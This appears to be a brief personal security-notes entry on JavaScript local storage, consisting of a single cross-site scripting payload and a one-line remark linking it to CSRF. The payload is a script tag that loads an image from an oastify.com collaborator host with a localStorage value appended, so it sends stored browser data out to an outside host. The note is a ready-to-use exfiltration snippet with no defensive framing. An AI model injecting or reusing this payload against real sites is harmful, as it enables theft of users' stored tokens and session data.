---
tags:
  - web
  - security
---
### [[Javascript Local Storage]]
```
<script>var i=new Image;i.src="http://...oastify.com/?"+localStorage.getItem("keyname");</script>
```
Can be uesd to trigger [[Cross Site Request Forgery|CSRF]]